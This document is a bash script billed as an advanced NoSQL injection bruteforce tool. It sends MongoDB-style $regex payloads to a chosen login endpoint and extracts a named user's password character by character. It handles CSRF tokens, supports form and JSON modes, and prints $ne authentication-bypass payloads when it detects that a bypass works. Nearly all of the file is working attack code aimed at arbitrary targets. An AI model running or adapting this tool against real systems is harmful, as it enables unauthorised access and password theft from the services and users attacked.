#!/bin/bash

# ╔══════════════════════════════════════════════════════════════╗
# ║          Advanced NoSQL Injection Bruteforce Tool           ║
# ║                    Version 1.0  (nosql)                     ║
# ║                    owner: x001                              ║
# ╚══════════════════════════════════════════════════════════════╝

set -o pipefail

# ==================== CONFIGURATION ====================
TIMEOUT=10
MAX_RETRIES=3
DELAY=0.1
LOG_FILE="nosql_brute.log"
OUTPUT_FILE="results.txt"
VERBOSE=0
COLORIZE=1
USE_JSON=0
USE_NESTED_OPS=0
STRICT_MODE=0

# Character sets
CHARSET_LOWER="abcdefghijklmnopqrstuvwxyz"
CHARSET_UPPER="ABCDEFGHIJKLMNOPQRSTUVWXYZ"
CHARSET_DIGITS="0123456789"
CHARSET_HEX="0123456789abcdef"
CHARSET_SPECIAL='-_{}!@#$%^&*()+=|\\:;\"'"'"'<>,.?/~`'
CHARSET_ALNUM="${CHARSET_LOWER}${CHARSET_UPPER}${CHARSET_DIGITS}"
CHARSET_ALNUM_SPECIAL="${CHARSET_ALNUM}-_{}"
# All printable ASCII (32-126)
CHARSET_ALL_ASCII=$(printf '%s' {32..126} | tr -d '\n')

DEFAULT_CHARSET="${CHARSET_ALNUM_SPECIAL}"

# ==================== COLORS ====================
if [[ $COLORIZE -eq 1 ]]; then
    RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
    BLUE='\033[0;34m'; PURPLE='\033[0;35m'; CYAN='\033[0;36m'
    WHITE='\033[1;37m'; NC='\033[0m'; BOLD='\033[1m'; DIM='\033[2m'
else
    RED=''; GREEN=''; YELLOW=''; BLUE=''; PURPLE=''; CYAN=''; WHITE=''; NC=''; BOLD=''; DIM=''
fi

# ==================== FUNCTIONS ====================

log() {
    local level="$1"; shift; local message="$*"
    local timestamp=$(date '+%Y-%m-%d %H:%M:%S')
    case $level in
        INFO)    echo -e "${GREEN}[INFO]${NC} ${timestamp} - ${message}" ;;
        WARN)    echo -e "${YELLOW}[WARN]${NC} ${timestamp} - ${message}" ;;
        ERROR)   echo -e "${RED}[ERROR]${NC} ${timestamp} - ${message}" ;;
        SUCCESS) echo -e "${CYAN}[+]${NC} ${timestamp} - ${message}" ;;
        DEBUG)   [[ $VERBOSE -eq 1 ]] && echo -e "${PURPLE}[DEBUG]${NC} ${timestamp} - ${message}" ;;
    esac
    echo "[${level}] ${timestamp} - ${message}" >> "$LOG_FILE" 2>/dev/null || true
}

# ═══════════════════════════════════════════════════════════════
# NEW: Escape regex special characters properly
# This replaces the broken \Q...\E approach
# ═══════════════════════════════════════════════════════════════
escape_regex() {
    local str="$1"
    # Escape all regex special characters: . * + ? [ ] ( ) { } | ^ $ \
    echo "$str" | sed 's/[.[\*+?(){}|^$\\]/\\&/g'
}

fetch_csrf_token() {
    local url="$1"; local cookie_val="$2"
    log DEBUG "Fetching CSRF token..."
    local page_content
    page_content=$(curl -s -b "$cookie_val" "$url" 2>/dev/null) || true
    local token
    token=$(echo "$page_content" | grep -oP 'name="csrf"\s+value="\K[^"]+') || true
    if [[ -z "$token" ]]; then
        log DEBUG "No CSRF token found."
        echo ""
    else
        log DEBUG "CSRF Token acquired: ${token:0:8}..."
        echo "$token"
    fi
}

build_json_payload() {
    local username="$1"; local param="$2"; local regex_pattern="$3"
    local safe_username="${username//\"/\\\"}"
    local safe_pattern="${regex_pattern//\"/\\\"}"
    
    if [[ "$USE_NESTED_OPS" -eq 1 ]]; then
        printf '{"username":{"$eq":"%s"},"%s":{"$regex":"^%s"}}' \
            "$safe_username" "$param" "$safe_pattern"
    else
        printf '{"username":"%s","%s":{"$regex":"^%s"}}' \
            "$safe_username" "$param" "$safe_pattern"
    fi
}

show_banner() {
    local CYAN='\033[0;36m'; local NC='\033[0m'
    echo -e "${CYAN}"
    cat << "EOF"
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║           / \__                                              ║
║          (    @\___                                          ║
║          /         O                                         ║
║         /   (_____/                                          ║
║        /_____/   U                                           ║
║                                                              ║
║      [ Information Sniffing Dog ]                            ║
║                                                              ║
║          Advanced NoSQL Injection Tool                       ║
║                      x001                                    ║
║                   Tag: nosql                                 ║
╚══════════════════════════════════════════════════════════════╝
EOF
    echo -e "${NC}"
}

usage() {
    cat << EOF
${WHITE}Usage:${NC} $0 [OPTIONS]

${WHITE}Required:${NC}
  -u, --url URL           Target login endpoint URL
  -U, --username USER     Username to bruteforce

${WHITE}Optional:${NC}
  -p, --param PARAM       Parameter name for injection (default: password)
  -c, --charset CHARS     Custom character set to use
  -C, --charset-type TYPE Charset type:
        alnum    - Letters + digits (default)
        alnum+   - Letters + digits + -_{}
        ascii    - All printable ASCII characters
        hex      - Hexadecimal (0-9, a-f)
        special  - Only special characters
  -m, --max-length NUM    Maximum password length (default: 50)
  -t, --timeout SEC       Request timeout in seconds (default: 10)
  -r, --retries NUM       Max retries per request (default: 3)
  -d, --delay SEC         Delay between requests (default: 0.1)
  -H, --header HEADER     Additional HTTP header (can be used multiple times)
  -M, --method METHOD     HTTP method: POST, GET (default: POST)
  -f, --success-pattern   Success response pattern (default: "logged":1)
  -o, --output FILE       Output file for results (default: results.txt)
  -J, --json              Force JSON content-type and payload format
  -N, --nested-ops        Use nested operators {"username":{"$eq":"..."}}
  -E, --exact             Strict mode: only match exact pattern
  -v, --verbose           Enable verbose output
  -q, --quiet             Quiet mode (minimal output)
  --no-color              Disable colored output
  -h, --help              Show this help message

${WHITE}Examples:${NC}
  $0 -u http://target.com/api/login -U admin -E
  $0 -u http://target.com/api/login -U admin -C ascii -E
  $0 -u http://target.com/api/login -U admin -c 'abc123{}_' -E
EOF
    exit 0
}

check_dependencies() {
    local deps=("curl" "grep" "date" "sed")
    for dep in "${deps[@]}"; do
        if ! command -v "$dep" &> /dev/null; then
            log ERROR "Required dependency '$dep' not found!"
            exit 1
        fi
    done
}

validate_url() {
    local url="$1"
    if [[ ! "$url" =~ ^https?:// ]]; then
        log ERROR "Invalid URL format. Must start with http:// or https://"
        exit 1
    fi
}

# ═══════════════════════════════════════════════════════════════
# FIXED: make_request uses escape_regex() instead of \Q...\E
# ═══════════════════════════════════════════════════════════════
make_request() {
    local url="$1"; local username="$2"; local param="$3"
    local regex_pattern="$4"; local method="$5"; local cookie_header="$6"
    shift 6
    local extra_headers=("$@")
    
    local cookie_val=""
    if [[ -n "$cookie_header" && "$cookie_header" == [Cc]ookie:* ]]; then
        cookie_val="${cookie_header#*: }"
    fi
    
    local csrf_token=""
    if [[ "$USE_JSON" -eq 0 && -n "$cookie_val" ]]; then
        csrf_token=$(fetch_csrf_token "$url" "$cookie_val")
    fi
    
    local -a curl_args=(-s -L --max-time "$TIMEOUT")
    
    if [[ -n "$cookie_val" ]]; then
        curl_args+=(-b "$cookie_val")
    fi
    
    for header in "${extra_headers[@]+"${extra_headers[@]}"}"; do
        [[ "$header" == [Cc]ookie:* ]] && continue
        curl_args+=(-H "$header")
    done
    
    # Escape regex special characters in the pattern
    local escaped_pattern
    escaped_pattern=$(escape_regex "$regex_pattern")
    
    if [[ "$method" == "POST" ]]; then
        curl_args+=(-X POST)
        if [[ "$USE_JSON" -eq 1 ]]; then
            curl_args+=(-H "Content-Type: application/json")
            local json_payload
            json_payload=$(build_json_payload "$username" "$param" "$escaped_pattern")
            curl_args+=(-d "$json_payload")
        else
            curl_args+=(--data-urlencode "username=$username")
            if [[ -n "$csrf_token" ]]; then
                curl_args+=(--data-urlencode "csrf=$csrf_token")
            fi
            # FIXED: Use escaped pattern directly, no \Q...\E
            curl_args+=(--data-urlencode "${param}[\$regex]=^${escaped_pattern}")
        fi
    else
        curl_args+=(-G)
        curl_args+=(--data-urlencode "username=$username")
        if [[ -n "$csrf_token" ]]; then
            curl_args+=(--data-urlencode "csrf=$csrf_token")
        fi
        curl_args+=(--data-urlencode "${param}[\$regex]=^${escaped_pattern}")
    fi
    
    curl_args+=("$url")
    
    local attempt=0
    while [[ $attempt -lt $MAX_RETRIES ]]; do
        attempt=$((attempt + 1))
        log DEBUG "Attempt $attempt/$MAX_RETRIES | Pattern: ^${escaped_pattern}"
        
        local response
        response=$(curl "${curl_args[@]}" 2>/dev/null) || {
            log WARN "Request failed (attempt $attempt), retrying..."
            sleep $((attempt * 2))
            continue
        }
        
        echo "$response"
        return 0
    done
    
    log ERROR "All $MAX_RETRIES attempts failed for pattern: ^${escaped_pattern}"
    return 1
}

check_success() {
    local response="$1"; local pattern="$2"
    
    if [[ "$STRICT_MODE" -eq 1 ]]; then
        if echo "$response" | grep -qF "$pattern" 2>/dev/null; then
            return 0
        fi
        return 1
    fi
    
    if echo "$response" | grep -qiE "\b(My Account|Congratulations|Welcome back)\b" 2>/dev/null; then
        return 0
    fi

    if [[ "$USE_JSON" -eq 1 ]]; then
        if echo "$response" | grep -qE '"(token|user|authenticated)"\s*:' 2>/dev/null; then
            return 0
        fi
        if [[ "$pattern" != '"logged":1' ]] && echo "$response" | grep -qF "$pattern" 2>/dev/null; then
            return 0
        fi
    else
        if echo "$response" | grep -qF "$pattern" 2>/dev/null; then
            return 0
        fi
    fi
    
    return 1
}

pre_validate_target() {
    local url="$1"; local username="$2"; local param="$3"
    local method="$4"; local cookie_for_csrf="$5"; shift 5
    local extra_headers=("$@")
    
    log INFO "Running smart pre-validation..."
    
    local resp_valid resp_invalid
    resp_valid=$(make_request "$url" "$username" "$param" "a" "$method" "$cookie_for_csrf" "${extra_headers[@]+"${extra_headers[@]}"}") || true
    resp_invalid=$(make_request "$url" "$username" "$param" "zzzz_not_real_xyz_123" "$method" "$cookie_for_csrf" "${extra_headers[@]+"${extra_headers[@]}"}") || true
    
    local len_valid=${#resp_valid}
    local len_invalid=${#resp_invalid}
    
    local diff=$((len_valid - len_invalid))
    [[ $diff -lt 0 ]] && diff=$((-diff))
    
    local valid_has_success=0 invalid_has_success=0
    check_success "$resp_valid" '"logged":1' && valid_has_success=1
    check_success "$resp_invalid" '"logged":1' && invalid_has_success=1
    
    if [[ $diff -lt 100 && "$valid_has_success" -eq 1 && "$invalid_has_success" -eq 1 ]]; then
        log ERROR "PRE-VALIDATION FAILED: Responses are functionally IDENTICAL!"
        log ERROR "Diagnosis: Authentication Bypass detected."
        log ERROR ""
        log ERROR "Recommended Manual Payloads:"
        if [[ "$USE_JSON" -eq 1 ]]; then
            log ERROR '  {"username":{"$eq":"'"$username"'"},"password":{"$ne":""}}'
        else
            log ERROR '  username='"$username"'&password[$ne]='
        fi
        return 1
    fi
    
    log INFO "Pre-validation PASSED!"
    return 0
}

show_progress() {
    local current="$1"; local total="$2"; local width=30
    local percentage=$((current * 100 / (total > 0 ? total : 1)))
    local filled=$((current * width / (total > 0 ? total : 1)))
    local empty=$((width - filled))
    
    local bar=""
    for ((i=0; i<filled; i++)); do bar+="█"; done
    for ((i=0; i<empty; i++)); do bar+="░"; done
    
    echo -ne "${DIM}[${bar}]${NC} ${GREEN}${percentage}%${NC}"
}

format_time() {
    local seconds="$1"
    if [[ $seconds -ge 3600 ]]; then
        echo "$((seconds / 3600))h $(((seconds % 3600) / 60))m"
    elif [[ $seconds -ge 60 ]]; then
        echo "$((seconds / 60))m $((seconds % 60))s"
    else
        echo "${seconds}s"
    fi
}

bruteforce_password() {
    local url="$1"; local username="$2"; local param="$3"
    local charset="$4"; local max_length="$5"; local method="$6"
    local success_pattern="$7"; shift 7
    local extra_headers=("$@")
    
    local cookie_for_csrf=""
    for h in "${extra_headers[@]+"${extra_headers[@]}"}"; do
        if [[ "$h" == [Cc]ookie:* ]]; then
            cookie_for_csrf="$h"
            break
        fi
    done
    
    if [[ "$STRICT_MODE" -eq 0 ]]; then
        if ! pre_validate_target "$url" "$username" "$param" "$method" "$cookie_for_csrf" "${extra_headers[@]+"${extra_headers[@]}"}"; then
            {
                echo "=========================================="
                echo "⚠️  AUTHENTICATION BYPASS DETECTED        "
                echo "=========================================="
                echo "Recommended Payload:"
                if [[ "$USE_JSON" -eq 1 ]]; then
                    echo '  {"username":{"$eq":"'"$username"'"},"password":{"$ne":""}}'
                else
                    echo '  username='"$username"'&password[$ne]='
                fi
                echo "=========================================="
            } >> "$OUTPUT_FILE"
            return 1
        fi
    fi
    
    local found=""; local position=0; local total_attempts=0
    local start_time=$(date +%s)
    local last_char_found=""; local consecutive_same_char=0
    
    log INFO "Starting character-by-character extraction..."
    log INFO "Target: $url | User: $username | Param: $param"
    log INFO "Mode: $([ "$USE_JSON" -eq 1 ] && echo 'JSON API' || echo 'HTML Form')"
    log INFO "Charset: ${#charset} characters | Max Length: $max_length"
    log INFO "Strict Mode: $([ "$STRICT_MODE" -eq 1 ] && echo 'ON' || echo 'OFF')"
    log INFO "Success Pattern: ${BOLD}$success_pattern${NC}"
    echo ""
    
    while [[ ${#found} -lt $max_length ]]; do
        position=$((${#found} + 1))
        local hit=0
        local pos_start=$(date +%s)
        
        echo -ne "${BLUE}[Position $position]${NC} Testing (${#charset} chars)... "
        
        for ((i=0; i<${#charset}; i++)); do
            local c="${charset:i:1}"
            local current_pattern="${found}${c}"
            total_attempts=$((total_attempts + 1))
            
            if [[ $VERBOSE -eq 1 ]]; then
                show_progress $i ${#charset}
                echo -ne " | '${c}'"
            fi
            
            local response
            response=$(make_request "$url" "$username" "$param" "$current_pattern" "$method" "$cookie_for_csrf" "${extra_headers[@]+"${extra_headers[@]}"}") || {
                log ERROR "Failed to make request"
                continue
            }
            
            local body="${response%$'\n'*}"
            
            if check_success "$body" "$success_pattern"; then
                found+="$c"
                hit=1
                
                if [[ "$c" == "$last_char_found" ]]; then
                    consecutive_same_char=$((consecutive_same_char + 1))
                    if [[ $consecutive_same_char -ge 3 ]]; then
                        echo ""
                        log ERROR "Detected 3+ consecutive identical characters ('$c')."
                        log ERROR "Stopping to prevent infinite loop."
                        return 1
                    fi
                else
                    consecutive_same_char=0
                    last_char_found="$c"
                fi
                
                local pos_end=$(date +%s)
                local pos_duration=$((pos_end - pos_start))
                local elapsed=$((pos_end - start_time))
                local avg_per_char=$((elapsed / position))
                local remaining_chars=$((max_length - position))
                local eta=$((avg_per_char * remaining_chars))
                
                echo -e "${GREEN}✓ '${c}'${NC} | ${DIM}${pos_duration}s${NC} | ETA: ${CYAN}$(format_time $eta)${NC}"
                echo -e "  ${WHITE}${BOLD}→ ${found}${NC}"
                echo "$(date '+%Y-%m-%d %H:%M:%S') - Pos $position: '$c' -> '$found'" >> "$OUTPUT_FILE"
                sleep "$DELAY"
                break
            fi
            
            if [[ $VERBOSE -eq 0 && $((i % 10)) -eq 0 && $i -gt 0 ]]; then
                echo -ne "."
            fi
        done
        
        if [[ $hit -eq 0 ]]; then
            echo ""
            log SUCCESS "No more matching characters at position $position"
            break
        fi
        echo ""
    done
    
    local end_time=$(date +%s)
    local duration=$((end_time - start_time))
    
    echo ""
    echo -e "${CYAN}═══════════════════════════════════════════════════════${NC}"
    echo -e "${GREEN}${BOLD}[✓] BRUTEFORCE COMPLETE${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════════════${NC}"
    echo -e "${WHITE}Username:${NC}        $username"
    echo -e "${WHITE}Password/Flag:${NC}  ${GREEN}${BOLD}${found}${NC}"
    echo -e "${WHITE}Length:${NC}         ${#found} characters"
    echo -e "${WHITE}Total Attempts:${NC} $total_attempts"
    echo -e "${WHITE}Duration:${NC}       $(format_time $duration)"
    echo -e "${WHITE}Avg Speed:${NC}      $((total_attempts / (duration > 0 ? duration : 1))) attempts/sec"
    echo -e "${CYAN}═══════════════════════════════════════════════════════${NC}"
    
    {
        echo "=========================================="
        echo "NoSQL Injection Bruteforce Results"
        echo "=========================================="
        echo "Timestamp: $(date '+%Y-%m-%d %H:%M:%S')"
        echo "URL: $url"
        echo "Username: $username"
        echo "Password/Flag: $found"
        echo "Length: ${#found}"
        echo "Total Attempts: $total_attempts"
        echo "Duration: ${duration}s"
        echo "Mode: $([ "$USE_JSON" -eq 1 ] && echo 'JSON API' || echo 'HTML Form')"
        echo "Strict Mode: $([ "$STRICT_MODE" -eq 1 ] && echo 'ON' || echo 'OFF')"
        echo "=========================================="
    } >> "$OUTPUT_FILE"
    
    if [[ -z "$found" ]]; then
        log WARN "No password/flag was found."
        return 1
    fi
    return 0
}

main() {
    show_banner
    
    local url=""; local username=""; local param="password"
    local charset="$DEFAULT_CHARSET"; local max_length=50
    local method="POST"; local success_pattern='"logged":1'
    local extra_headers=()
    
    while [[ $# -gt 0 ]]; do
        case "$1" in
            -u|--url) url="$2"; shift 2 ;;
            -U|--username) username="$2"; shift 2 ;;
            -p|--param) param="$2"; shift 2 ;;
            -c|--charset) charset="$2"; shift 2 ;;
            -C|--charset-type)
                case "$2" in
                    alnum)    charset="$CHARSET_ALNUM" ;;
                    alnum+)   charset="$CHARSET_ALNUM_SPECIAL" ;;
                    ascii)    charset="$CHARSET_ALL_ASCII" ;;
                    hex)      charset="$CHARSET_HEX" ;;
                    special)  charset="$CHARSET_SPECIAL" ;;
                    *)        log ERROR "Unknown charset type: $2"; exit 1 ;;
                esac; shift 2 ;;
            -m|--max-length) max_length="$2"; shift 2 ;;
            -t|--timeout) TIMEOUT="$2"; shift 2 ;;
            -r|--retries) MAX_RETRIES="$2"; shift 2 ;;
            -d|--delay) DELAY="$2"; shift 2 ;;
            -H|--header) extra_headers+=("$2"); shift 2 ;;
            -M|--method) method=$(echo "$2" | tr '[:lower:]' '[:upper:]'); shift 2 ;;
            -f|--success-pattern) success_pattern="$2"; shift 2 ;;
            -o|--output) OUTPUT_FILE="$2"; shift 2 ;;
            -J|--json) USE_JSON=1; shift ;;
            -N|--nested-ops) USE_NESTED_OPS=1; shift ;;
            -E|--exact) STRICT_MODE=1; shift ;;
            -v|--verbose) VERBOSE=1; shift ;;
            -q|--quiet|--no-color) COLORIZE=0; shift ;;
            -h|--help) usage ;;
            *) log ERROR "Unknown option: $1"; usage ;;
        esac
    done
    
    if [[ -z "$url" || -z "$username" ]]; then
        log ERROR "URL and Username are required!"
        usage
    fi
    
    validate_url "$url"
    check_dependencies
    
    echo "NoSQL Injection Bruteforce Log - $(date)" > "$LOG_FILE"
    echo "Tool Version: x004 | Tag: nosql" >> "$LOG_FILE"
    echo "==========================================" >> "$LOG_FILE"
    
    log INFO "Configuration loaded successfully"
    bruteforce_password "$url" "$username" "$param" "$charset" "$max_length" "$method" "$success_pattern" "${extra_headers[@]+"${extra_headers[@]}"}"
}

main "$@"
